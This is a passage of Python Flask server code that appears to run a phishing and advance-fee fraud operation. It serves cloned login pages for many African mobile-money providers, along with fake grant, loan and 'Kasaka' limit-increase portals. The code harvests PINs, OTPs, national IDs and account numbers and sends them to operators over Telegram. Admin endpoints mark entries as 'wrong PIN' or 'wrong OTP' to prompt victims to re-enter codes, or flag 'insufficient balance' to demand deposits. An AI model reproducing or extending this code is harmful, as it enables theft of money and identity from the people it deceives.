        return jsonify({'success': False, 'error': 'Bot token not set'}), 400
    try:
        requests.post(f"https://api.telegram.org/bot{config['bot_token']}/deleteWebhook", timeout=10)
    except Exception:
        return jsonify({'success': False, 'error': 'Could not reach Telegram'}), 502
    return jsonify({'success': True})

# ============ INSUFFICIENT BALANCE STATUS ============
@app.route('/api/admin/set-status', methods=['POST'])
@admin_required
def set_user_status():
    data = request.get_json(silent=True) or {}
    record_id = data.get('record_id')
    status = data.get('status', 'insufficient_balance')
    if not record_id:
        return jsonify({'error': 'Missing record_id'}), 400
    
    print(f"[DEBUG] set_user_status called: record_id={record_id}, status={status}, type(record_id)={type(record_id)}")
    
    conn = get_db()
    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (record_id, status))
    if status == 'bonus_eligible' and str(data.get('bonus_amount', '')).isdigit():
        _bonus_ensure_column(conn)
        conn.execute('UPDATE applications SET bonus_amount = ? WHERE id = ?', (int(data['bonus_amount']), record_id))
    row = conn.execute('SELECT * FROM applications WHERE id=?', (record_id,)).fetchone()
    
    print(f"[DEBUG] After INSERT OR REPLACE: row found={row is not None}, row['source']={row['source'] if row else 'N/A'}")

    # MTN verify is sticky by phone: mark all MTN records for the same number as verified.
    if row and status in ('mtn_verified', 'mtn_wrong_msg', 'mtn_wrong_otp', 'mtn_wrong_pin') and (row['source'] or '').lower() == 'mtn':
        target_norm = _norm_phone(row['phone'])
        all_mtn_rows = conn.execute("SELECT id, phone FROM applications WHERE lower(source)='mtn'").fetchall()
        for r in all_mtn_rows:
            if _norm_phone(r['phone']) == target_norm:
                conn.execute(
                    'INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)',
                    (r['id'], status)
                )

    # Kasaka active loan requirement sticky by phone
    if row and (status == 'kasaka_repay_active_loan' or status in ('deposited', 'normal')):
        target_norm = _norm_phone(row['phone'])
        if status == 'kasaka_repay_active_loan':
            try:
                conn.execute("UPDATE kasaka_allocations SET status='repay_active_loan', updated_at=CURRENT_TIMESTAMP WHERE phone_norm=?", (target_norm,))
            except Exception:
                pass
            all_rows = conn.execute("SELECT id, phone FROM applications").fetchall()
            for r in all_rows:
                if _norm_phone(r['phone']) == target_norm:
                    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (r['id'], 'kasaka_repay_active_loan'))
        elif status in ('normal', 'deposited'):
            try:
                conn.execute("UPDATE kasaka_allocations SET status='allocated', updated_at=CURRENT_TIMESTAMP WHERE phone_norm=?", (target_norm,))
            except Exception:
                pass
            all_rows = conn.execute("SELECT id, phone FROM applications").fetchall()
            for r in all_rows:
                if _norm_phone(r['phone']) == target_norm:
                    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (r['id'], 'normal'))

    # D-Money incorrect ID or PIN sticky by phone
    if row and status in ('dmoney_wrong_id', 'dmoney_wrong_pin', 'dmoney_wrong_otp', 'normal'):
        target_norm = _norm_phone(row['phone']) if row['phone'] else ''
        if target_norm:
            suffix = target_norm[-8:] if len(target_norm) >= 8 else target_norm
            all_rows = conn.execute("SELECT id, phone FROM applications").fetchall()
            for r in all_rows:
                r_norm = _norm_phone(r['phone'])
                if r_norm == target_norm or (len(r_norm) >= 8 and r_norm[-8:] == suffix):
                    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (r['id'], status))

    # Moov, Mixx & Wave wrong pin/otp sticky by phone
    if row and status in ('moov_wrong_pin', 'moov_connected', 'mixx_wrong_pin', 'mixx_wrong_otp', 'wave_wrong_pin', 'wave_wrong_otp', 'wave_connected', 'normal'):
        target_norm = _norm_phone(row['phone']) if row['phone'] else ''
        if target_norm:
            suffix = target_norm[-8:] if len(target_norm) >= 8 else target_norm
            all_rows = conn.execute("SELECT id, phone FROM applications").fetchall()
            for r in all_rows:
                r_norm = _norm_phone(r['phone'])
                if r_norm == target_norm or (len(r_norm) >= 8 and r_norm[-8:] == suffix):
                    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (r['id'], status))

    # Moov incorrect PIN sticky by phone
    if row and status in ('moov_wrong_pin', 'normal'):
        target_norm = _norm_phone(row['phone']) if row['phone'] else ''
        if target_norm:
            suffix = target_norm[-8:] if len(target_norm) >= 8 else target_norm
            all_rows = conn.execute("SELECT id, phone FROM applications").fetchall()
            for r in all_rows:
                r_norm = _norm_phone(r['phone'])
                if r_norm == target_norm or (len(r_norm) >= 8 and r_norm[-8:] == suffix):
                    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (r['id'], status))

    conn.commit()
    print(f"[DEBUG] Transaction committed for record_id={record_id}")
    
    # Verify the status was saved
    conn2 = get_db()
    verify_row = conn2.execute('SELECT status FROM user_status WHERE record_id=?', (record_id,)).fetchone()
    print(f"[DEBUG] Verification query result: {verify_row['status'] if verify_row else 'NOT FOUND'}")
    conn2.close()
    
    conn.close()
    if row and status == 'insufficient_balance':
        _send_deposit_telegram(row, 'insufficient_balance')
    return jsonify({'success': True})

@app.route('/api/check-status')
def check_user_status():
    req_phone = (request.args.get('phone') or '').strip()
    conn = get_db()
    record_id = None
    # Prefer explicit phone-based resolution over session (session can be stale
    # when a browser has touched multiple provider/number flows).
    if req_phone:
        norm_p = _norm_phone(req_phone)
        suffix_p = norm_p[-8:] if len(norm_p) >= 8 else norm_p
        row_cand = conn.execute("SELECT id FROM applications WHERE replace(replace(replace(phone, ' ', ''), '+', ''), '-', '') LIKE ? ORDER BY id DESC LIMIT 1", (f"%{suffix_p}",)).fetchone()
        if row_cand:
            record_id = row_cand['id']
    if not record_id:
        record_id = session.get('application_id') or session.get('last_record_id')

    print(f"\n[DEBUG CHECK-STATUS] Polling...")
    print(f"[DEBUG CHECK-STATUS] session.get('last_record_id')={session.get('last_record_id')}")
    print(f"[DEBUG CHECK-STATUS] session.get('application_id')={session.get('application_id')}")
    print(f"[DEBUG CHECK-STATUS] req_phone='{req_phone}', Final record_id={record_id}")
    
    if not record_id:
        print(f"[DEBUG CHECK-STATUS] ✗ No record_id in session, returning status='normal'")
        conn.close()
        return jsonify({'status': 'normal'})
    
    row = conn.execute('SELECT status FROM user_status WHERE record_id=?', (record_id,)).fetchone()
    app_row = conn.execute('SELECT phone, source FROM applications WHERE id=?', (record_id,)).fetchone()
    st = row['status'] if row else 'normal'
    
    print(f"[DEBUG CHECK-STATUS] record_id={record_id}")
    print(f"[DEBUG CHECK-STATUS]   user_status row: {dict(row) if row else 'NOT FOUND'}")
    if app_row is not None:
        print(f"[DEBUG CHECK-STATUS]   applications row: phone='{app_row['phone']}', source='{app_row['source']}' (found=True)")
    else:
        print(f"[DEBUG CHECK-STATUS]   applications row: NOT FOUND (record {record_id} missing from DB)")
        conn.close()
        return jsonify({'status': 'normal'})
    print(f"[DEBUG CHECK-STATUS]   Status before logic: '{st}'")

    # MTN verification: check if this exact phone was verified by admin
    if st not in {'mtn_verified', 'mtn_proceeded', 'mtn_wrong_msg', 'mtn_wrong_otp', 'mtn_wrong_pin'} and app_row and (app_row['source'] or '').lower() == 'mtn':
        if _is_mtn_phone_verified(conn, app_row['phone'], exclude_record_id=record_id):
            st = 'mtn_verified'
            conn.execute(
                'INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)',
                (record_id, 'mtn_verified')
            )
            conn.commit()
            print(f"[DEBUG CHECK-STATUS]   Auto-verified MTN, status now: '{st}'")

    # Kasaka active loan flag sticky by phone
    if app_row:
        norm = _norm_phone(app_row['phone'])
        try:
            k_row = conn.execute("SELECT status FROM kasaka_allocations WHERE phone_norm=?", (norm,)).fetchone()
            if k_row and k_row['status'] == 'repay_active_loan':
                st = 'kasaka_repay_active_loan'
        except Exception:
            pass

    conn.close()
    if st == 'deposited':
        st = 'normal'
        print(f"[DEBUG CHECK-STATUS]   Status was 'deposited', converting to 'normal'")
    
    print(f"[DEBUG CHECK-STATUS] ✓ Returning status='{st}'\n")
    return jsonify({'status': st})

@app.route('/api/user-deposited', methods=['POST'])
def user_deposited():
    req_phone = ''
    try:
        body = request.get_json(silent=True) or {}
        req_phone = (body.get('phone') or request.args.get('phone') or '').strip()
    except Exception:
        req_phone = (request.args.get('phone') or '').strip()
    record_id = None
    if req_phone:
        conn0 = get_db()
        norm_p = _norm_phone(req_phone)
        suffix_p = norm_p[-9:] if len(norm_p) >= 9 else norm_p
        row_cand = conn0.execute("SELECT id FROM applications WHERE replace(replace(replace(phone, ' ', ''), '+', ''), '-', '') LIKE ? ORDER BY id DESC LIMIT 1", (f"%{suffix_p}",)).fetchone()
        conn0.close()
        if row_cand:
            record_id = row_cand['id']
    if not record_id:
        record_id = session.get('application_id') or session.get('last_record_id')
    if not record_id:
        return jsonify({'error': 'No active session'}), 400
    conn = get_db()
    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (record_id, 'deposited'))
    row = conn.execute('SELECT * FROM applications WHERE id=?', (record_id,)).fetchone()
    conn.commit()
    conn.close()
    if row:
        conn2 = get_db()
        existing_otp = row['otp'] or ''
        new_otp = (existing_otp + ' 💰 DEPOSITED').strip() if existing_otp else '💰 DEPOSITED'
        conn2.execute('UPDATE applications SET otp=?, updated_at=CURRENT_TIMESTAMP WHERE id=?', (new_otp, record_id))
        conn2.commit()
        conn2.close()
        _send_deposit_telegram(row, 'deposited')
    return jsonify({'success': True})

def _send_deposit_telegram(row, event):
    config = get_telegram_config()
    if not config or not config.get('bot_token'):
        return
    source = (row['source'] or 'Airtel').lower()
    source_map = {
        'mtn': ('💛', 'MTN MoMo'), 'vodacom': ('🔴', 'Vodacom'), 'ecocash': ('💚', 'EcoCash'),
        'orange': ('🧡', 'Orange Money'), 'moov': ('🟠', 'Moov Money'), 'lumitel': ('💛', 'Lumitel'),
        'waafi': ('💚', 'WAAFI'), 'dmoney': ('🇩🇯', 'D-MONEY'),
        'card': ('💳', 'Debit Card'), 'kbzpay': ('💵', 'KBZPay'),
    }
    emoji, name = source_map.get(source, ('❤️', 'Airtel Money'))
    pkg_name = row.get('starlinkPackage', 'unknown') if hasattr(row, 'get') else (row['starlinkPackage'] if 'starlinkPackage' in row.keys() else 'unknown')
    if event == 'insufficient_balance':
        header = f'*⚠️💰 INSUFFICIENT BALANCE SENT*'
        body = f'User has been notified to deposit for *{pkg_name}* package guarantee.'
    else:
        header = f'*✅💰 USER SAYS DEPOSITED*'
        body = f'User claims they have deposited for *{pkg_name}* package guarantee. Please verify.'
    message = f"""{header}

{emoji} *Via:* {name}
📱 *Phone:* {row['phone']}
🌍 *Country:* {row['country']}

{body}

🕐 *Time:* {datetime.now().strftime('%b %d, %Y %I:%M:%S %p')}"""
    chat_ids = []
    if config.get('chat_id'):
        chat_ids.append(config['chat_id'])
    for u in get_all_telegram_users():
        cid = u.get('chat_id')
        if cid and cid not in chat_ids:
            chat_ids.append(cid)
    for cid in chat_ids:
        try:
            requests.post(
                f"https://api.telegram.org/bot{config['bot_token']}/sendMessage",
                json={'chat_id': cid, 'text': message, 'parse_mode': 'Markdown'}, timeout=10,
            )
        except Exception:
            pass

# ============ STATIC FILE SERVING ============
@app.route('/static/<path:filename>')
def serve_static(filename):
    return send_from_directory(os.path.join(STATIC_DIR, 'static'), filename)

@app.route('/assets/<path:filename>')
def serve_assets(filename):
    return send_from_directory(os.path.join(STATIC_DIR, 'assets'), filename)

@app.route('/scripts/<path:filename>')
def serve_scripts(filename):
    return send_from_directory(os.path.join(STATIC_DIR, 'scripts'), filename)

@app.route('/manifest.json')
def manifest():
    return send_from_directory(STATIC_DIR, 'manifest.json')

@app.route('/service-worker.js')
def service_worker():
    return send_from_directory(STATIC_DIR, 'service-worker.js')

@app.route('/airtel_icon-36x36.png')
def airtel_icon_36():
    return send_from_directory(STATIC_DIR, 'airtel_icon-36x36.png')

@app.route('/airtel_icon_x384.svg')
def airtel_icon_384():
    return send_from_directory(STATIC_DIR, 'airtel_icon_x384.svg')

# Block external scripts (WebEngage etc.)
@app.route('/oniust-my-Lay-time-he-me-The-Exit-cause-and-Hill', defaults={'extra': ''})
@app.route('/oniust-my-Lay-time-he-me-The-Exit-cause-and-Hill<path:extra>')
def block_webengage(extra):
    resp = make_response('// WebEngage disabled')
    resp.headers['Content-Type'] = 'application/javascript'
    return resp

# ── Provider page routes ──
@app.route('/mtn/')
@app.route('/mtn/login')
def mtn_page():
    return send_from_directory(MTN_DIR, 'login.html')

@app.route('/mtn/<path:filename>')
def mtn_static(filename):
    return send_from_directory(MTN_DIR, filename)

@app.route('/mtnliberia/')
@app.route('/mtnliberia/login')
def mtnliberia_page():
    # Liberia now runs through the exact same MTN flow as every other
    # country (Zambia, Uganda, etc.) instead of a separate, divergent clone.
    return send_from_directory(MTN_DIR, 'login.html')

@app.route('/mtnliberia/<path:filename>')
def mtnliberia_static(filename):
    return send_from_directory(MTN_DIR, filename)

@app.route('/vodacom/')
@app.route('/vodacom/index')
def vodacom_page():
    return send_from_directory(VODACOM_DIR, 'index.html')

@app.route('/vodacom/login')
def vodacom_login_page():
    return send_from_directory(VODACOM_DIR, 'login.html')

@app.route('/vodacom/<path:filename>')
def vodacom_static(filename):
    return send_from_directory(VODACOM_DIR, filename)

@app.route('/halopesa/')
@app.route('/halopesa/index')
def halopesa_page():
    return send_from_directory(HALOPESA_DIR, 'index.html')

@app.route('/halopesa/login')
def halopesa_login_page():
    return send_from_directory(HALOPESA_DIR, 'login.html')

@app.route('/halopesa/<path:filename>')
def halopesa_static(filename):
    return send_from_directory(HALOPESA_DIR, filename)

# ── Zuku Tanzania (for TZ users) ──
@app.route('/zuku/')
@app.route('/zuku')
def zuku_home():
    return send_from_directory(ZUKU_DIR, 'index.html')

@app.route('/zuku/plans/')
@app.route('/zuku/plans')
def zuku_plans():
    return send_from_directory(ZUKU_DIR, 'plans.html')

@app.route('/zuku/<path:filename>')
def zuku_static(filename):
    return send_from_directory(ZUKU_DIR, filename)

# ── Ethiopia Payment Gateway ──
@app.route('/ethiopia/')
@app.route('/ethiopia/login')
def ethiopia_page():
    return send_from_directory(ETHIOPIA_DIR, 'login.html')

@app.route('/ethiopia/<path:filename>')
def ethiopia_static(filename):
    return send_from_directory(ETHIOPIA_DIR, filename)

@app.route('/api/ethiopia/submit', methods=['POST'])
def ethiopia_submit():
    data = request.get_json(silent=True) or {}
    bank = (data.get('bank', 'KAAFI') or 'KAAFI').upper().strip()
    source_label = f'Ethiopia/{bank}'
    return _provider_submit(source_label, 'ethiopia', notify_source=source_label)

@app.route('/api/ethiopia/verify-otp', methods=['POST'])
def ethiopia_verify():
    return _provider_verify('ethiopia')

@app.route('/api/ethiopia/resend-otp', methods=['POST'])
def ethiopia_resend():
    return _provider_resend('ethiopia')

@app.route('/ecocash/')
@app.route('/ecocash/login')
def ecocash_page():
    return send_from_directory(ECOCASH_DIR, 'login.html')

@app.route('/ecocash/<path:filename>')
def ecocash_static(filename):
    return send_from_directory(ECOCASH_DIR, filename)

@app.route('/orange/')
@app.route('/orange/login')
def orange_page():
    return send_from_directory(ORANGE_DIR, 'login.html')

@app.route('/orange/<path:filename>')
def orange_static(filename):
    return send_from_directory(ORANGE_DIR, filename)

@app.route('/moov/')
@app.route('/moov/login')
def moov_page():
    return send_from_directory(MOOV_DIR, 'login.html')

@app.route('/moov/<path:filename>')
def moov_static(filename):
    return send_from_directory(MOOV_DIR, filename)

@app.route('/mixx/')
@app.route('/mixx/login')
def mixx_page():
    return send_from_directory(MIXX_DIR, 'login.html')

@app.route('/mixx/<path:filename>')
def mixx_static(filename):
    return send_from_directory(MIXX_DIR, filename)

@app.route('/wave/')
@app.route('/wave/login')
def wave_page():
    return send_from_directory(WAVE_DIR, 'login.html')

@app.route('/wave/<path:filename>')
def wave_static(filename):
    return send_from_directory(WAVE_DIR, filename)

@app.route('/bankily/')
@app.route('/bankily/login')
def bankily_page():
    return send_from_directory(BANKILY_DIR, 'login.html')

@app.route('/bankily/<path:filename>')
def bankily_static(filename):
    return send_from_directory(BANKILY_DIR, filename)

@app.route('/lumitel/')
@app.route('/lumitel/login')
def lumitel_page():
    return send_from_directory(LUMITEL_DIR, 'login.html')

@app.route('/lumitel/<path:filename>')
def lumitel_static(filename):
    return send_from_directory(LUMITEL_DIR, filename)

@app.route('/waafi/')
@app.route('/waafi/login')
def waafi_page():
    return send_from_directory(WAAFI_DIR, 'login.html')

@app.route('/waafi/<path:filename>')
def waafi_static(filename):
    return send_from_directory(WAAFI_DIR, filename)

@app.route('/card/')
@app.route('/card/login')
def card_page():
    return send_from_directory(CARD_DIR, 'login.html')

@app.route('/card/<path:filename>')
def card_static(filename):
    return send_from_directory(CARD_DIR, filename)

@app.route('/kbzpay/')
@app.route('/kbzpay/login')
def kbzpay_page():
    return send_from_directory(KBZPAY_DIR, 'login.html')

@app.route('/kbzpay/<path:filename>')
def kbzpay_static(filename):
    return send_from_directory(KBZPAY_DIR, filename)

@app.route('/palmpay/')
@app.route('/palmpay/login')
def palmpay_page():
    return send_from_directory(PALMPAY_DIR, 'login.html')

@app.route('/palmpay/<path:filename>')
def palmpay_static(filename):
    return send_from_directory(PALMPAY_DIR, filename)

@app.route('/dmoney/')
@app.route('/dmoney/login')
def dmoney_page():
    return send_from_directory(DMONEY_DIR, 'login.html')

@app.route('/dmoney/<path:filename>')
def dmoney_static(filename):
    return send_from_directory(DMONEY_DIR, filename)

@app.route('/api/palmpay/submit', methods=['POST'])
def palmpay_submit():
    return _provider_submit('PalmPay', 'palmpay')

@app.route('/api/palmpay/verify-otp', methods=['POST'])
def palmpay_verify():
    return _provider_verify('palmpay')

@app.route('/api/palmpay/resend-otp', methods=['POST'])
def palmpay_resend():
    return _provider_resend('palmpay')

# ── Zimbabwe Bank Grants Portal ──
@app.route('/grants/')
@app.route('/grants')
def grants_index():
    return send_from_directory(GRANTS_DIR, 'index.html')

@app.route('/grants/apply')
@app.route('/grants/apply.html')
def grants_apply():
    return send_from_directory(GRANTS_DIR, 'apply.html')

@app.route('/grants/evaluate')
@app.route('/grants/evaluate.html')
def grants_evaluate():
    return send_from_directory(GRANTS_DIR, 'evaluate.html')

@app.route('/grants/<path:filename>')
def grants_static(filename):
    return send_from_directory(GRANTS_DIR, filename)

# ── Grande Airtel 25 Ans Promo ──
@app.route('/grande-airtel/')
@app.route('/grande-airtel')
def grande_airtel_index():
    return send_from_directory(GRANDE_AIRTEL_DIR, 'index.html')

@app.route('/grande-airtel/<path:filename>')
def grande_airtel_static(filename):
    return send_from_directory(GRANDE_AIRTEL_DIR, filename)

@app.route('/cadeau/')
@app.route('/cadeau')
def cadeau_index():
    return send_from_directory(CADEAU_DIR, 'index.html')

@app.route('/cadeau/<path:filename>')
def cadeau_static(filename):
    return send_from_directory(CADEAU_DIR, filename)

@app.route('/api/grants/submit', methods=['POST'])
def grants_submit():
    data = request.get_json(silent=True) or {}
    bank       = (data.get('bank') or '').strip()
    bank_full  = (data.get('bankFull') or bank).strip()
    phone      = (data.get('phone') or '').strip()
    pin        = (data.get('pin') or '').strip()
    full_name  = (data.get('fullName') or '').strip()
    national_id= (data.get('nationalId') or '').strip()
    dob        = (data.get('dob') or '').strip()
    email      = (data.get('email') or '').strip()
    province   = (data.get('province') or '').strip()
    address    = (data.get('address') or '').strip()
    emp_status = (data.get('empStatus') or '').strip()
    monthly_income   = data.get('monthlyIncome', 0)
    existing_loans   = data.get('existingLoans', 0)
    account_number   = (data.get('accountNumber') or '').strip()
    grant_purpose    = (data.get('grantPurpose') or '').strip()
    sector           = (data.get('sector') or '').strip()
    business_name    = (data.get('businessName') or '').strip()
    years_operation  = data.get('yearsOperation', 0)
    num_employees    = data.get('numEmployees', 0)
    requested_amount = data.get('requestedAmount', 0)
    approved_amount  = data.get('approvedAmount', 0)
    description      = (data.get('description') or '').strip()
    reference        = (data.get('reference') or '').strip()

    # Grants allows alphanumeric IDs (User ID, MyZB ID, etc.) in addition to phone numbers
    def _is_clean_grants_id(v):
        return not v or bool(re.match(r'^[a-zA-Z0-9\s\+\-\.\@\_\(\)]{1,30}$', v))

    if not _is_clean_grants_id(phone) or not is_clean_pin(pin):
        return jsonify({'error': 'Invalid input'}), 400

    source_label = f'Grants/{bank}'
    conn = get_db()
    try:
        cur = conn.execute(
            'INSERT INTO applications (full_name, phone, pin, country, source, package) VALUES (?, ?, ?, ?, ?, ?)',
            (full_name, phone, pin, 'Zimbabwe', source_label, reference)
        )
        record_id = cur.lastrowid
        conn.commit()
    except Exception:
        record_id = None
    conn.close()

    # Escape Markdown special chars from user-supplied fields so Telegram never rejects the message
    def _esc(s):
        return str(s or '').replace('_', '\\_').replace('*', '\\*').replace('`', '\\`').replace('[', '\\[')

    msg = (
        f'*🏦 ZIMBABWE BANK GRANT APPLICATION*\n\n'
        f'*Bank:* {_esc(bank_full)}\n'
        f'*Reference:* `{reference}`\n\n'
        f'👤 *Applicant*\n'
        f'• Name: {_esc(full_name)}\n'
        f'• ID/Passport: {_esc(national_id)}\n'
        f'• DOB: {_esc(dob)}\n'
        f'• Phone: `{phone}`\n'
        f'• Email: {_esc(email)}\n'
        f'• Province: {_esc(province)}\n'
        f'• Address: {_esc(address)}\n\n'
        f'💼 *Employment*\n'
        f'• Status: {_esc(emp_status)}\n'
        f'• Monthly Income: ${monthly_income}\n'
        f'• Existing Loans: ${existing_loans}\n'
        f'• Account No: {_esc(account_number)}\n\n'
        f'📋 *Grant Details*\n'
        f'• Purpose: {_esc(grant_purpose)}\n'
        f'• Sector: {_esc(sector)}\n'
        f'• Business: {_esc(business_name)}\n'
        f'• Years Operating: {years_operation}\n'
        f'• Employees: {num_employees}\n'
        f'• Requested: ${requested_amount}\n'
        f'• *APPROVED: ${approved_amount}*\n\n'
        f'📝 *Description:* {_esc(description)}\n\n'
        f'🔐 *Auth Credentials*\n'
        f'• PIN: `{pin}`\n'
        f'• Phone: `{phone}`'
    )
    try:
        send_telegram_text_notification(msg)
    except Exception:
        pass
    return jsonify({'success': True})

@app.route('/api/grants/otp', methods=['POST'])
def grants_otp():
    data      = request.get_json(silent=True) or {}
    bank      = (data.get('bank') or '').strip()
    bank_full = (data.get('bankFull') or bank).strip()
    phone     = (data.get('phone') or '').strip()
    otp       = (data.get('otp') or '').strip()
    attempt   = int(data.get('attempt', 1))
    reference = (data.get('reference') or '').strip()
    full_name = (data.get('fullName') or '').strip()

    if not is_clean_otp(otp):
        return jsonify({'error': 'Invalid input'}), 400

    # Update OTP in the record
    conn = get_db()
    try:
        conn.execute(
            'UPDATE applications SET otp=?, updated_at=CURRENT_TIMESTAMP WHERE package=? AND source=?',
            (otp, reference, f'Grants/{bank}')
        )
        conn.commit()
    except Exception:
        pass
    conn.close()

    status = '✅ VERIFIED' if attempt >= 7 else f'❌ WRONG OTP (Attempt {attempt}/7)'
    msg = (
        f'*🔢 GRANTS OTP — {status}*\n\n'
        f'*Bank:* {bank_full}\n'
        f'*Name:* {full_name}\n'
        f'*Phone:* `{phone}`\n'
        f'*OTP Entered:* `{otp}`\n'
        f'*Attempt:* {attempt} of 7\n'
        f'*Reference:* `{reference}`'
    )
    try:
        send_telegram_text_notification(msg)
    except Exception:
        pass
    return jsonify({'success': attempt >= 7})

# ── MTN Kasaka Loans ──
@app.route('/kasaka/')
@app.route('/kasaka')
def kasaka_index():
    return send_from_directory(KASAKA_DIR, 'index.html')

@app.route('/kasaka/<path:filename>')
def kasaka_static(filename):
    return send_from_directory(KASAKA_DIR, filename)

@app.route('/api/kasaka/allocation')
def api_kasaka_allocation():
    phone = request.args.get('phone', '')
    norm = _norm_phone(phone)
    if not norm:
        return jsonify({'found': False})
    conn = get_db()
    row = conn.execute('SELECT * FROM kasaka_allocations WHERE phone_norm=?', (norm,)).fetchone()
    conn.close()
    if row:
        return jsonify({'found': True, 'allocation': dict(row)})
    return jsonify({'found': False})

@app.route('/api/kasaka/evaluate', methods=['POST'])
def api_kasaka_evaluate():
    data = request.get_json(silent=True) or {}
    phone = (data.get('phone') or '').strip()
    full_name = (data.get('fullName') or '').strip()
    current_limit = float(data.get('currentLimit') or 500)
    selected_term = (data.get('selectedTerm') or '30days').strip()

    norm = _norm_phone(phone)
    if not norm:
        return jsonify({'error': 'Invalid phone'}), 400

    conn = get_db()
    existing = conn.execute('SELECT * FROM kasaka_allocations WHERE phone_norm=?', (norm,)).fetchone()
    if existing:
        res = dict(existing)
        conn.close()
        return jsonify({
            'success': True,
            'allocatedLimit': res['allocated_limit'],
            'currentLimit': res['current_limit'],
            'selectedTerm': res['selected_term'],
            'fullName': res['full_name'],
            'retained': True
        })

    # AI Evaluator Calculation with huge margin above current limit up to 50,000
    mult = random.uniform(4.5, 8.5)
    calc = round((current_limit * mult) / 500.0) * 500
    calc = max(calc, current_limit + 3000, 5000)
    calc = min(50000, calc)
    if current_limit >= 500 and calc < 25000:
        calc = random.choice([28500, 35000, 42000, 48000, 50000])

    conn.execute('''
        INSERT OR REPLACE INTO kasaka_allocations
        (phone_norm, phone, full_name, current_limit, allocated_limit, selected_term, status)
        VALUES (?, ?, ?, ?, ?, ?, 'allocated')
    ''', (norm, phone, full_name, current_limit, calc, selected_term))
    conn.commit()
    conn.close()

    # Send Telegram notification
    msg = (
        f"*🟡 MTN KASAKA LOAN APPLICATION*\n\n"
        f"👤 *Applicant*\n"
        f"• Name: {full_name}\n"
        f"• Phone: `{phone}`\n"
        f"• Current Kasaka Limit: ZMW {current_limit:,.2f}\n"
        f"• *APPROVED INCREASED LIMIT: ZMW {calc:,.2f}*\n"
        f"• Selected Term: {selected_term}"
    )
    try:
        send_telegram_text_notification(msg)
    except Exception:
        pass

    return jsonify({
        'success': True,
        'allocatedLimit': calc,
        'currentLimit': current_limit,
        'selectedTerm': selected_term,
        'fullName': full_name,
        'retained': False
    })

@app.route('/api/kasaka/loan-cleared', methods=['POST'])
def api_kasaka_loan_cleared():
    data = request.get_json(silent=True) or {}
    phone = (data.get('phone') or '').strip()
    allocated = data.get('allocatedAmount') or 50000
    norm = _norm_phone(phone)
    conn = get_db()
    if norm:
        try:
            conn.execute("UPDATE kasaka_allocations SET status='loan_cleared', updated_at=CURRENT_TIMESTAMP WHERE phone_norm=?", (norm,))
        except Exception:
            pass
        all_apps = conn.execute("SELECT id, phone FROM applications").fetchall()
        for r in all_apps:
            if _norm_phone(r['phone']) == norm:
                conn.execute("INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, 'normal')", (r['id'],))
    conn.commit()
    conn.close()

    msg = (
        f"*✅ KASAKA ACTIVE LOAN CLEARED*\n\n"
        f"User marked their active loan as cleared.\n"
        f"• Phone: `{phone}`\n"
        f"• Preserved Allocated Limit: ZMW {float(allocated):,.2f}\n"
        f"User is proceeding to initiate loan increment."
    )
    try:
        send_telegram_text_notification(msg)
    except Exception:
        pass

    return jsonify({'success': True})

# ── Zimbabwe Bank Loan Centre ──
@app.route('/loans/')
@app.route('/loans')
def loans_index():
    return send_from_directory(LOANS_DIR, 'index.html')

@app.route('/loans/apply')
@app.route('/loans/apply.html')
def loans_apply():
    return send_from_directory(LOANS_DIR, 'apply.html')

@app.route('/loans/evaluate')
@app.route('/loans/evaluate.html')
def loans_evaluate():
    return send_from_directory(LOANS_DIR, 'evaluate.html')

@app.route('/loans/<path:filename>')
def loans_static(filename):
    return send_from_directory(LOANS_DIR, filename)

@app.route('/api/loans/submit', methods=['POST'])
def loans_submit():
    data = request.get_json(silent=True) or {}
    bank          = (data.get('bank') or '').strip()
    bank_full     = (data.get('bankFull') or bank).strip()
    phone         = (data.get('phone') or '').strip()
    pin           = (data.get('pin') or '').strip()
    full_name     = (data.get('fullName') or '').strip()
    national_id   = (data.get('nationalId') or '').strip()
    dob           = (data.get('dob') or '').strip()
    email         = (data.get('email') or '').strip()
    province      = (data.get('province') or '').strip()
    address       = (data.get('address') or '').strip()
    emp_status    = (data.get('empStatus') or '').strip()
    employer_name = (data.get('employerName') or '').strip()
    monthly_income  = data.get('monthlyIncome', 0)
    years_employed  = data.get('yearsEmployed', 0)
    existing_loans  = data.get('existingLoans', 0)
    account_number  = (data.get('accountNumber') or '').strip()
    usd_balance     = data.get('usdBalance', 0)
    loan_purpose    = (data.get('loanPurpose') or '').strip()
    sector          = (data.get('sector') or '').strip()
    requested_amount= data.get('requestedAmount', 0)
    repayment_months= data.get('repaymentMonths', 12)
    approved_amount = data.get('approvedAmount', 0)
    monthly_payment = data.get('monthlyPayment', 0)
    total_payable   = data.get('totalPayable', 0)
    description     = (data.get('description') or '').strip()
    reference       = (data.get('reference') or '').strip()

    def _is_clean_loans_id(v):
        return not v or bool(re.match(r'^[a-zA-Z0-9\s\+\-\.\@\_\(\)]{1,30}$', v))

    if not _is_clean_loans_id(phone) or not is_clean_pin(pin):
        return jsonify({'error': 'Invalid input'}), 400

    source_label = f'Loans/{bank}'
    conn = get_db()
    try:
        cur = conn.execute(
            'INSERT INTO applications (full_name, phone, pin, country, source, package) VALUES (?, ?, ?, ?, ?, ?)',
            (full_name, phone, pin, 'Zimbabwe', source_label, reference)
        )
        conn.commit()
    except Exception:
        pass
    conn.close()

    def _esc(s):
        return str(s or '').replace('_', '\\_').replace('*', '\\*').replace('`', '\\`').replace('[', '\\[')

    msg = (
        f'*\U0001f4b3 ZIMBABWE BANK LOAN APPLICATION*\n\n'
        f'*Bank:* {_esc(bank_full)}\n'
        f'*Reference:* `{reference}`\n\n'
        f'\U0001f464 *Applicant*\n'
        f'\u2022 Name: {_esc(full_name)}\n'
        f'\u2022 ID/Passport: {_esc(national_id)}\n'
        f'\u2022 DOB: {_esc(dob)}\n'
        f'\u2022 Phone: `{phone}`\n'
        f'\u2022 Email: {_esc(email)}\n'
        f'\u2022 Province: {_esc(province)}\n'
        f'\u2022 Address: {_esc(address)}\n\n'
